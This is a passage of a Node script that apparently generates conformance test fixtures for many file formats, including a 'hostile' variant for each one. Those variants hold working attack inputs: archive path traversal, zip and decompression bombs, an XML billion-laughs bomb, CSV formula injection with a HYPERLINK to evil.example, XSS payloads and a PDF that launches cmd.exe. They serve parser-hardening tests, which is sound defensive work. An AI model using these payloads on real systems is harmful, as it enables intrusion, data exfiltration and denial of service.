    msgpack: () => Buffer.from('82a16101a162a374776f', 'hex'),
    joblib: () => py('import pickle,sys;sys.stdout.buffer.write(pickle.dumps({"a":1},protocol=4))'),
    elf: () => { const b = Buffer.alloc(64); Buffer.from('7f454c46020101', 'hex').copy(b); b.writeUInt16LE(3, 16); b.writeUInt16LE(0xb7, 18); b.writeUInt32LE(1, 20); b.writeUInt16LE(64, 52); return b; },
    'nii': () => niiHeader(),
    'nii.gz': () => gzipSync(niiHeader(), { level: 9 }),
    dcm: () => Buffer.concat([Buffer.alloc(128), enc('DICM'), Buffer.from('02000000554C04000C000000', 'hex'), Buffer.from('020010005549 12 00'.replace(/ /g, ''), 'hex'), enc('1.2.840.10008.1.2.1\0')]),
};
function niiHeader() {
    const h = Buffer.alloc(352); h.writeInt32LE(348, 0); h.writeInt16LE(3, 40); h.writeInt16LE(2, 42); h.writeInt16LE(2, 44); h.writeInt16LE(1, 46);
    h.writeInt16LE(2, 70); h.writeInt16LE(8, 72); h.writeFloatLE(1, 76); h.writeFloatLE(1, 80); h.writeFloatLE(1, 84); h.writeFloatLE(352, 108); h.write('n+1\0', 344, 'latin1');
    return Buffer.concat([h, Buffer.alloc(4, 1)]);
}

// ---------- hostile variants ----------
const nested = (open, close, n, mid = '') => open.repeat(n) + mid + close.repeat(n);
const BILLION = '<?xml version="1.0"?>\n<!DOCTYPE lolz [\n<!ENTITY lol "lol">\n' + Array.from({ length: 9 }, (_, i) => `<!ENTITY lol${i + 1} "${(i === 0 ? '&lol;' : `&lol${i};`).repeat(10)}">`).join('\n') + '\n]>\n';
const FORMULAS = '=cmd|\' /C calc\'!A0\n+cmd|\' /C calc\'!A0\n-2+3+cmd|\' /C calc\'!A0\n@SUM(1+1)*cmd|\' /C calc\'!A0\n=HYPERLINK("http://evil.example/?x="&A1,"click")';
function pngHuge(buf) {
    const b = Buffer.from(buf); if (b.length < 33) return undefined;
    b.writeUInt32BE(0x7fffffff, 16); b.writeUInt32BE(0x7fffffff, 20);
    b.writeUInt32BE(crc32(b.subarray(12, 29)) >>> 0, 29); return b;
}
function jpegHuge(buf) {
    const b = Buffer.from(buf);
    for (let i = 2; i < b.length - 9; i++) if (b[i] === 0xff && [0xc0, 0xc1, 0xc2].includes(b[i + 1])) { b.writeUInt16BE(0xffff, i + 5); b.writeUInt16BE(0xffff, i + 7); return b; }
    return undefined;
}
function sniffHostileImage(valid) {
    const b = valid;
    if (b.subarray(0, 4).toString('hex') === '89504e47') return pngHuge(b);
    if (b[0] === 0xff && b[1] === 0xd8) return jpegHuge(b);
    if (b.subarray(0, 3).toString() === 'GIF') { const c = Buffer.from(b); c.writeUInt16LE(0xffff, 6); c.writeUInt16LE(0xffff, 8); return c; }
    if (b.subarray(0, 2).toString() === 'BM' && b.length > 26) { const c = Buffer.from(b); c.writeInt32LE(0x7fffffff, 18); c.writeInt32LE(0x7fffffff, 22); return c; }
    if (b.subarray(0, 4).toString() === '8BPS' && b.length > 22) { const c = Buffer.from(b); c.writeUInt32BE(300000, 14); c.writeUInt32BE(300000, 18); return c; }
    if (b.subarray(0, 4).toString() === 'RIFF' && b.subarray(8, 12).toString() === 'WEBP' && b.subarray(12, 16).toString() === 'VP8X') { const c = Buffer.from(b); c.fill(0xff, 24, 30); return c; }
    return undefined;
}
const genericBinaryHostile = (valid) => { const c = Buffer.from(valid); if (c.length >= 16) c.fill(0xff, 4, 16); else c.fill(0xff, Math.min(1, c.length)); return c; };
const KB20 = 20 * 1024 * 1024;

async function hostileFor(ext, family, validBuf) {
    const isZip = validBuf && validBuf[0] === 0x50 && validBuf[1] === 0x4b;
    if (isZip || family === 'zip-container' || family === 'office-zip') {
        const z = validBuf && isZip ? await JSZip.loadAsync(validBuf) : new JSZip();
        z.file('../../../../tmp/uv-traversal.txt', 'traversal', { date: new Date(0) });
        z.file('/abs/uv-absolute.txt', 'absolute', { date: new Date(0) });
        z.file('bomb/zeros.bin', zeros(KB20), { compression: 'DEFLATE', date: new Date(0) });
        return z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
    }
    if (family === 'tar') {
        const p = wfile('hostile.tar');
        py('import tarfile,sys,io\nt=tarfile.open(sys.argv[1],"w",format=tarfile.USTAR_FORMAT)\nfor n in ["../../etc/uv-traversal","/abs/uv-absolute"]:\n    i=tarfile.TarInfo(n);d=b"x";i.size=1;t.addfile(i,io.BytesIO(d))\ni=tarfile.TarInfo("link");i.type=tarfile.SYMTYPE;i.linkname="/etc/passwd";t.addfile(i)\ni=tarfile.TarInfo("big.bin");i.size=0o77777777777;t.fileobj.write(i.tobuf(tarfile.USTAR_FORMAT))\nt.close()', p);
        const buf = readFileSync(p); unlinkSync(p); return buf;
    }
    if (family === 'compressed-stream') {
        const z = zeros(KB20);
        if (['gz', 'tgz', 'gzip'].includes(ext)) return gzipSync(z, { level: 9 });
        if (['xz', 'txz', 'lzma'].includes(ext)) return run('xz', ['-9', '-c', ...(ext === 'lzma' ? ['--format=lzma'] : [])], { input: z });
        if (['bz2', 'tbz2', 'tbz'].includes(ext)) return run('bzip2', ['-9', '-c'], { input: z });
        if (['zst', 'tzst'].includes(ext)) return run('zstd', ['-q', '-19', '-c'], { input: z });
        return deflateRawSync(z, { level: 9 });
    }
    if (family === 'markdown') return enc('# Hostile markdown\n\n[click](javascript:alert(1))\n[data](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)\n[vb](vbscript:msgbox(1))\n[file](file:///etc/passwd)\n\n<script>alert(document.domain)</script>\n<img src=x onerror="alert(1)">\n<iframe src="javascript:alert(1)"></iframe>\n<a href="jAvAsCrIpT:alert(1)">mixed case</a>\n\n![x](javascript:alert(1))\n\n' + '> '.repeat(500) + 'deep quote\n\n' + '['.repeat(2000) + 'x' + ']'.repeat(2000) + '\n');
    if (family === 'tabular-text') return enc((ext === 'tsv' ? 'a\tb\n' : 'a,b\n') + FORMULAS.split('\n').map((f) => (ext === 'tsv' ? `${f}\tx` : `"${f.replace(/"/g, '""')}",x`)).join('\n') + '\n' + (ext === 'tsv' ? 'x\t'.repeat(20000) : 'x,'.repeat(20000)) + '\n');
    if (ext === 'svg' || ext === 'svgz') {
        const s = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="64" height="48" onload="alert(1)"><script>alert(document.domain)</script><rect width="64" height="48" onclick="alert(2)" onmouseover="alert(3)"/><a xlink:href="javascript:alert(4)"><text y="20">x</text></a><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(5)"/></foreignObject><image href="http://evil.example/track.png"/><use href="file:///etc/passwd#x"/></svg>\n';
        return ext === 'svgz' ? gzipSync(enc(s)) : enc(s);
    }
    if (ext === 'htm') return enc('<!doctype html><html onload="alert(1)"><body><script>alert(document.domain)</script><img src=x onerror=alert(2)><a href="javascript:alert(3)">x</a><iframe src="javascript:alert(4)"></iframe><meta http-equiv="refresh" content="0;url=javascript:alert(5)"></body></html>\n' + nested('<div>', '</div>', 5000) + '\n');
    if (family === 'markup-xml') return enc(BILLION + '<root>&lol9;</root>\n' + nested('<a>', '</a>', 5000, 'x') + '\n');
    if (ext === 'ipynb') return enc(JSON.stringify({ cells: [{ cell_type: 'code', source: ['1'], metadata: JSON.parse(nested('{"a":', '}', 5000, '1')), outputs: [{ output_type: 'display_data', data: { 'text/html': '<script>alert(1)</script><img src=x onerror=alert(2)>' }, metadata: {} }], execution_count: 1 }], metadata: {}, nbformat: 4, nbformat_minor: 5 }));
    if (family === 'json') return enc(nested('[', ']', 5000, '1') + '\n' + nested('{"a":', '}', 5000, '1') + '\n');
    if (ext === 'eml' || ext === 'mbox' || ext === 'msg') return enc('From: a@example.com\r\nTo: b@example.com\r\nSubject: hostile\r\nMIME-Version: 1.0\r\nX-Injected: yes\r\nBcc: injected@example.com\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<script>alert(1)</script><img src=x onerror=alert(2)><a href="javascript:alert(3)">x</a><form action="http://evil.example"><input name=p></form>\r\n');
    if (ext === 'ics' || ext === 'vcf') return enc((ext === 'ics' ? 'BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:<script>alert(1)</script>\r\nDESCRIPTION:<img src=x onerror=alert(2)>\r\nURL:javascript:alert(3)\r\n' + 'X-A:' + 'a'.repeat(100000) + '\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n' : 'BEGIN:VCARD\r\nVERSION:3.0\r\nFN:<script>alert(1)</script>\r\nURL:javascript:alert(2)\r\nNOTE:' + 'a'.repeat(100000) + '\r\nEND:VCARD\r\n'));
    if (ext === 'url' || ext === 'lnk') return enc('[InternetShortcut]\r\nURL=javascript:alert(document.domain)\r\nIconFile=\\\\evil.example\\share\\icon.ico\r\n');
    if (ext === 'rtf') return enc('{\\rtf1\\ansi' + '{'.repeat(5000) + 'x' + '}'.repeat(5000) + '{\\object\\objemb{\\*\\objclass Package}{\\*\\objdata ' + '41'.repeat(1000) + '}}}\n');
    if (family === 'pdf') return enc('%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> /AA << /O << /S /Launch /F (cmd.exe) >> >> >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 2147483647 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 2147483647 2147483647] /Contents 4 0 R >>\nendobj\n4 0 obj\n' + nested('[', ']', 5000) + '\nendobj\ntrailer\n<< /Root 1 0 R /Size 5 >>\n%%EOF\n');
    if (family === 'database' && validBuf && validBuf.length >= 100 && validBuf.subarray(0, 15).toString() === 'SQLite format 3') { const c = Buffer.from(validBuf); c.writeUInt32BE(0x7fffffff, 28); c.writeUInt16BE(1, 16); c.writeUInt32BE(0x7fffffff, 36); return c; }
    if (family === 'image-raster' && validBuf) { const h = sniffHostileImage(validBuf); if (h) return h; }
    if (ext === 'parquet' || ext === 'parq' || ext === 'pq') { return Buffer.concat([enc('PAR1'), zeros(64), le32(0x7ffffff0), enc('PAR1')]); }
    if (family === 'crypto' && (ext === 'pem' || ext === 'crt' || ext === 'cer' || ext === 'pub' || ext === 'csr' || ext === 'asc')) return enc('-----BEGIN CERTIFICATE-----\n' + 'A'.repeat(300000) + '\n-----END CERTIFICATE-----\n-----BEGIN CERTIFICATE-----\n!!!notbase64!!!\n-----END CERTIFICATE-----\n');
    if (validBuf && validBuf.length && isText(validBuf)) return Buffer.concat([validBuf, enc('\n' + nested('[', ']', 5000) + '\n' + FORMULAS + '\n<script>alert(1)</script>\n<img src=x onerror=alert(1)>\n\0\0\0\n')]);
    if (validBuf && validBuf.length) return genericBinaryHostile(validBuf);
    return undefined;
}

// ---------- main ----------
function mutate(validBuf, ext) {
    const r = rng(seedOf(ext));
    const cut = validBuf.subarray(0, Math.max(1, Math.floor(validBuf.length / 2)));
    const c = Buffer.from(validBuf);
    const mid = Math.max(0, Math.floor(c.length / 2) - 8);
    for (let i = mid; i < Math.min(c.length, mid + 16); i++) c[i] = Math.floor(r() * 256);
    for (let i = 0; i < Math.min(4, c.length); i++) { let v = Math.floor(r() * 256); if (v === validBuf[i]) v = v ^ 0xff; c[i] = v; }
    return { truncated: cut, corrupt: c };
}

async function main() {
    mkdirSync(out, { recursive: true });
    const manifestPath = join(out, 'manifest.json');
    const prev = existsSync(manifestPath) ? JSON.parse(readFileSync(manifestPath, 'utf8')).extensions ?? {} : {};
    const index = buildIndex();
    const entries = {};
    let total = 0;
    const sizeOf = (p) => (existsSync(p) ? statSync(p).size : 0);
    const sources = {};

    const order = [...wanted.filter((e) => !ALIAS[e]), ...wanted.filter((e) => ALIAS[e])];
    for (const ext of order) {
        const dir = join(out, ext); mkdirSync(dir, { recursive: true });
        const f = (n) => join(dir, `${n}.${ext}`);
        const family = familyOf(ext);
        let source = prev[ext]?.source; let note = prev[ext]?.note ?? ''; let from = prev[ext]?.from;
        if (!existsSync(f('valid'))) {
            source = undefined; note = ''; from = undefined;
            const local = pickLocal(index, ext);
            if (local) { copyFileSync(local, f('valid')); source = 'real-existing'; from = local.startsWith(homedir()) ? local.replace(homedir(), '~') : local; }
            if (!source) {
                try {
                    const r = await generate(ext, f('valid'));
                    if (r) { source = r[0]; note = r[1]; }
                } catch (e) { note = `generator failed: ${String(e.message ?? e).split('\n')[0].slice(0, 160)}`; if (existsSync(f('valid'))) unlinkSync(f('valid')); }
            }
            if (!source && ALIAS[ext]) {
                const target = join(out, ALIAS[ext], `valid.${ALIAS[ext]}`);
                if (existsSync(target)) {
                    copyFileSync(target, f('valid')); source = entries[ALIAS[ext]]?.source ?? 'handbuilt';
                    note = `same format as .${ALIAS[ext]}: bytes copied from that fixture`;
                }
            }
            if (source && !existsSync(f('valid'))) source = undefined;
            if (source && sizeOf(f('valid')) === 0) { unlinkSync(f('valid')); source = undefined; note = 'generator produced an empty file'; }
        }
        if (!existsSync(f('valid'))) source = 'missing';
        const validBuf = existsSync(f('valid')) ? readFileSync(f('valid')) : undefined;

        if (!existsSync(f('empty'))) writeFileSync(f('empty'), Buffer.alloc(0));
        if (validBuf) {
            const m = mutate(validBuf, ext);
            if (!existsSync(f('truncated'))) writeFileSync(f('truncated'), m.truncated);
            if (!existsSync(f('corrupt'))) writeFileSync(f('corrupt'), m.corrupt);
        }
        if (!existsSync(f('hostile'))) {
            try { const h = await hostileFor(ext, family, validBuf); if (h && h.length) writeFileSync(f('hostile'), h); }
            catch (e) { note += ` hostile failed: ${String(e.message ?? e).split('\n')[0].slice(0, 100)}`; }
        }
        const fixtures = {};
        for (const n of ['valid', 'empty', 'truncated', 'corrupt', 'hostile']) {
            if (!existsSync(f(n))) continue;
            const b = readFileSync(f(n)); total += b.length;
            fixtures[n] = { size: b.length, sha256: sha(b) };
        }
        if (total > capBytes) throw new Error(`corpus is over the ${capBytes / 1048576} MB cap at .${ext}`);
        sources[source] = (sources[source] ?? 0) + 1;
        entries[ext] = { family, source, ...(note ? { note } : {}), ...(from ? { from } : {}), size: fixtures.valid?.size ?? 0, sha256: fixtures.valid?.sha256 ?? null, fixtures };
        process.stdout.write(`${ext.padEnd(14)} ${family.padEnd(18)} ${source}\n`);
    }

    const manifest = {
        generatedBy: 'scripts/make-conformance.mjs',
        registryExtensions: registry.length,
        extensionsInThisRun: wanted.length,
        totalBytes: total,
        sourceCounts: sources,
        missing: Object.keys(entries).filter((e) => entries[e].source === 'missing'),
        extensions: { ...(only ? prev : {}), ...entries },
    };
    writeFileSync(manifestPath, JSON.stringify(manifest, null, 2) + '\n');
    console.log(`\n${wanted.length} extensions, ${(total / 1048576).toFixed(1)} MB`, JSON.stringify(sources));
}

try { await main(); } finally {
    for (const n of readdirSync(work)) { try { unlinkSync(join(work, n)); } catch { /* nested work dirs are left in the OS temp folder */ } }
    try { rmdirSync(work); } catch { /* not empty: nested dirs from tools */ }
}
